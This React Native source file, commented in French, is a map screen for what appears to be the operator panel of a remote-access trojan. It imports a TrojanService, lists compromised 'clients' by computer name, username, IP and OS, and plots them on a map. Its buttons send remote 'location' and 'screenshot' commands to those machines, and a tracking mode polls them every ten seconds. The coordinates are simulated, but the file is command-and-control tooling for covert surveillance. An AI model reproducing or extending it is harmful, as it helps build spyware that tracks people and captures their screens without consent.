/**
 * ÉCRAN CARTE - GÉOLOCALISATION
 * ==============================
 * Affichage de la localisation des clients sur une carte
 */

import React, {useState, useEffect} from 'react';
import {
  View,
  StyleSheet,
  Dimensions,
  Alert,
} from 'react-native';
import {
  Card,
  Title,
  Paragraph,
  Button,
  Chip,
  FAB,
  Portal,
  Modal,
} from 'react-native-paper';
import MapView, {Marker, Callout} from 'react-native-maps';
import Icon from 'react-native-vector-icons/MaterialCommunityIcons';

import TrojanService from '../services/TrojanService';

const {width, height} = Dimensions.get('window');

const MapScreen = ({route}) => {
  const [clients, setClients] = useState([]);
  const [mapRegion, setMapRegion] = useState({
    latitude: 48.8566, // Paris par défaut
    longitude: 2.3522,
    latitudeDelta: 0.1,
    longitudeDelta: 0.1,
  });
  const [selectedClient, setSelectedClient] = useState(null);
  const [showClientModal, setShowClientModal] = useState(false);
  const [trackingMode, setTrackingMode] = useState(false);

  useEffect(() => {
    loadClientsLocation();
    
    if (trackingMode) {
      const interval = setInterval(loadClientsLocation, 10000);
      return () => clearInterval(interval);
    }
  }, [trackingMode]);

  const loadClientsLocation = async () => {
    try {
      const clientsList = await TrojanService.getClients();
      
      // Simuler des coordonnées GPS pour les clients
      const clientsWithLocation = clientsList.map(client => ({
        ...client,
        latitude: 48.8566 + (Math.random() - 0.5) * 0.5,
        longitude: 2.3522 + (Math.random() - 0.5) * 0.5,
        accuracy: Math.floor(Math.random() * 100) + 10,
        lastLocationUpdate: new Date().toISOString(),
      }));
      
      setClients(clientsWithLocation);
      
      // Centrer la carte sur les clients
      if (clientsWithLocation.length > 0) {
        const avgLat = clientsWithLocation.reduce((sum, client) => sum + client.latitude, 0) / clientsWithLocation.length;
        const avgLng = clientsWithLocation.reduce((sum, client) => sum + client.longitude, 0) / clientsWithLocation.length;
        
        setMapRegion({
          latitude: avgLat,
          longitude: avgLng,
          latitudeDelta: 0.1,
          longitudeDelta: 0.1,
        });
      }
      
    } catch (error) {
      console.error('Erreur chargement localisation:', error);
    }
  };

  const getMarkerColor = (client) => {
    const now = new Date();
    const lastSeen = new Date(client.lastSeen);
    const diffMinutes = (now - lastSeen) / (1000 * 60);
    
    if (diffMinutes < 5) return '#27ae60'; // Vert - en ligne
    if (diffMinutes < 15) return '#f39c12'; // Orange - récent  
    return '#e74c3c'; // Rouge - déconnecté
  };

  const getMarkerIcon = (client) => {
    if (client.os.toLowerCase().includes('android')) return 'cellphone-android';
    if (client.os.toLowerCase().includes('ios')) return 'cellphone-iphone';
    if (client.os.toLowerCase().includes('windows')) return 'laptop-windows';
    if (client.os.toLowerCase().includes('mac')) return 'laptop-mac';
    return 'laptop';
  };

  const showClientDetails = (client) => {
    setSelectedClient(client);
    setShowClientModal(true);
  };

  const requestLocationUpdate = async (clientId) => {
    try {
      Alert.alert(
        'Mise à jour GPS',
        'Demander une mise à jour de la position GPS?',
        [
          {text: 'Annuler', style: 'cancel'},
          {
            text: 'Confirmer',
            onPress: async () => {
              const result = await TrojanService.sendCommand(clientId, 'location');
              Alert.alert(
                result.success ? '✅ Succès' : '❌ Échec',
                result.success ? 'Demande de géolocalisation envoyée' : 'Échec de la demande'
              );
            }
          }
        ]
      );
    } catch (error) {
      Alert.alert('Erreur', 'Impossible de demander la position');
    }
  };

  const toggleTracking = () => {
    setTrackingMode(!trackingMode);
    if (!trackingMode) {
      Alert.alert(
        '🌍 Mode Suivi Activé',
        'La position des clients sera mise à jour automatiquement toutes les 10 secondes'
      );
    }
  };

  return (
    <View style={styles.container}>
      
      {/* Statistiques en haut */}
      <Card style={styles.statsCard}>
        <Card.Content style={styles.statsContent}>
          <View style={styles.statItem}>
            <Icon name="map-marker" size={20} color="#27ae60" />
            <Paragraph style={styles.statText}>
              {clients.length} clients localisés
            </Paragraph>
          </View>
          <View style={styles.statItem}>
            <Icon name="radar" size={20} color={trackingMode ? '#27ae60' : '#7f8c8d'} />
            <Paragraph style={styles.statText}>
              Suivi {trackingMode ? 'ON' : 'OFF'}
            </Paragraph>
          </View>
          <View style={styles.statItem}>
            <Icon name="clock" size={20} color="#3498db" />
            <Paragraph style={styles.statText}>
              Mis à jour: {new Date().toLocaleTimeString()}
            </Paragraph>
          </View>
        </Card.Content>
      </Card>

      {/* Carte */}
      <MapView
        style={styles.map}
        region={mapRegion}
        onRegionChange={setMapRegion}
        showsUserLocation={false}
        showsMyLocationButton={false}
        mapType="standard">
        
        {clients.map(client => (
          <Marker
            key={client.id}
            coordinate={{
              latitude: client.latitude,
              longitude: client.longitude,
            }}
            pinColor={getMarkerColor(client)}
            onPress={() => showClientDetails(client)}>
            
            <View style={[styles.customMarker, {backgroundColor: getMarkerColor(client)}]}>
              <Icon
                name={getMarkerIcon(client)}
                size={20}
                color="white"
              />
            </View>
            
            <Callout>
              <View style={styles.callout}>
                <Title style={styles.calloutTitle}>{client.computerName}</Title>
                <Paragraph>{client.username}</Paragraph>
                <Paragraph>{client.ip}</Paragraph>
                <Paragraph>Précision: ±{client.accuracy}m</Paragraph>
              </View>
            </Callout>
          </Marker>
        ))}
      </MapView>

      {/* Modal détails client */}
      <Portal>
        <Modal
          visible={showClientModal}
          onDismiss={() => setShowClientModal(false)}
          contentContainerStyle={styles.modal}>
          {selectedClient && (
            <Card>
              <Card.Content>
                <Title>📍 {selectedClient.computerName}</Title>
                
                <View style={styles.clientDetails}>
                  <Paragraph>👤 Utilisateur: {selectedClient.username}</Paragraph>
                  <Paragraph>🌐 IP: {selectedClient.ip}</Paragraph>
                  <Paragraph>💻 OS: {selectedClient.os}</Paragraph>
                  <Paragraph>📍 Position: {selectedClient.latitude.toFixed(4)}, {selectedClient.longitude.toFixed(4)}</Paragraph>
                  <Paragraph>🎯 Précision: ±{selectedClient.accuracy}m</Paragraph>
                  <Paragraph>🕒 Dernière maj: {new Date(selectedClient.lastLocationUpdate).toLocaleString()}</Paragraph>
                </View>

                <View style={styles.modalActions}>
                  <Button
                    mode="outlined"
                    icon="crosshairs-gps"
                    onPress={() => {
                      setShowClientModal(false);
                      requestLocationUpdate(selectedClient.id);
                    }}
                    style={styles.modalButton}>
                    Actualiser GPS
                  </Button>
                  <Button
                    mode="outlined"
                    icon="camera"
                    onPress={() => {
                      setShowClientModal(false);
                      TrojanService.sendCommand(selectedClient.id, 'screenshot');
                    }}
                    style={styles.modalButton}>
                    Screenshot
                  </Button>
                </View>

                <Button
                  mode="contained"
                  onPress={() => setShowClientModal(false)}
                  style={styles.closeButton}>
                  Fermer
                </Button>
              </Card.Content>
            </Card>
          )}
        </Modal>
      </Portal>

      {/* Légende */}
      <Card style={styles.legendCard}>
        <Card.Content>
          <Title style={styles.legendTitle}>Légende</Title>
          <View style={styles.legend}>
            <View style={styles.legendItem}>
              <View style={[styles.legendColor, {backgroundColor: '#27ae60'}]} />
              <Paragraph style={styles.legendText}>En ligne (moins de 5 min)</Paragraph>
            </View>
            <View style={styles.legendItem}>
              <View style={[styles.legendColor, {backgroundColor: '#f39c12'}]} />
              <Paragraph style={styles.legendText}>Récent (moins de 15 min)</Paragraph>
            </View>
            <View style={styles.legendItem}>
              <View style={[styles.legendColor, {backgroundColor: '#e74c3c'}]} />
              <Paragraph style={styles.legendText}>Déconnecté (plus de 15 min)</Paragraph>
            </View>
          </View>
        </Card.Content>
      </Card>

      {/* FABs */}
      <FAB
        style={styles.trackingFab}
        icon={trackingMode ? 'radar' : 'radar-off'}
        label={trackingMode ? 'Arrêter Suivi' : 'Démarrer Suivi'}
        onPress={toggleTracking}
        color={trackingMode ? '#27ae60' : '#7f8c8d'}
      />

      <FAB
        style={styles.refreshFab}
        icon="refresh"
        small
        onPress={loadClientsLocation}
      />
    </View>
  );
};

const styles = StyleSheet.create({
  container: {
    flex: 1,
    backgroundColor: '#2c3e50',
  },
  statsCard: {
    margin: 16,
    backgroundColor: '#34495e',
  },
  statsContent: {
    flexDirection: 'row',
    justifyContent: 'space-around',
  },
  statItem: {
    alignItems: 'center',
  },
  statText: {
    color: '#ecf0f1',
    fontSize: 12,
    marginTop: 4,
  },
  map: {
    flex: 1,
    marginHorizontal: 16,
    borderRadius: 10,
  },
  customMarker: {
    width: 40,
    height: 40,
    borderRadius: 20,
    justifyContent: 'center',
    alignItems: 'center',
    borderWidth: 2,
    borderColor: 'white',
  },
  callout: {
    padding: 8,
    minWidth: 150,
  },
  calloutTitle: {
    fontSize: 14,
    fontWeight: 'bold',
  },
  modal: {
    backgroundColor: 'white',
    padding: 20,
    margin: 20,
    borderRadius: 10,
  },
  clientDetails: {
    marginVertical: 16,
  },
  modalActions: {
    flexDirection: 'row',
    justifyContent: 'space-around',
    marginVertical: 16,
  },
  modalButton: {
    flex: 1,
    marginHorizontal: 4,
  },
  closeButton: {
    backgroundColor: '#e74c3c',
    marginTop: 8,
  },
  legendCard: {
    margin: 16,
    backgroundColor: '#34495e',
  },
  legendTitle: {
    color: '#ecf0f1',
    fontSize: 16,
    marginBottom: 8,
  },
  legend: {
    flexDirection: 'row',
    justifyContent: 'space-around',
  },
  legendItem: {
    alignItems: 'center',
    flex: 1,
  },
  legendColor: {
    width: 12,
    height: 12,
    borderRadius: 6,
    marginBottom: 4,
  },
  legendText: {
    color: '#bdc3c7',
    fontSize: 10,
    textAlign: 'center',
  },
  trackingFab: {
    position: 'absolute',
    margin: 16,
    right: 0,
    bottom: 80,
    backgroundColor: '#3498db',
  },
  refreshFab: {
    position: 'absolute',
    margin: 16,
    right: 0,
    bottom: 16,
    backgroundColor: '#27ae60',
  },
});

export default MapScreen;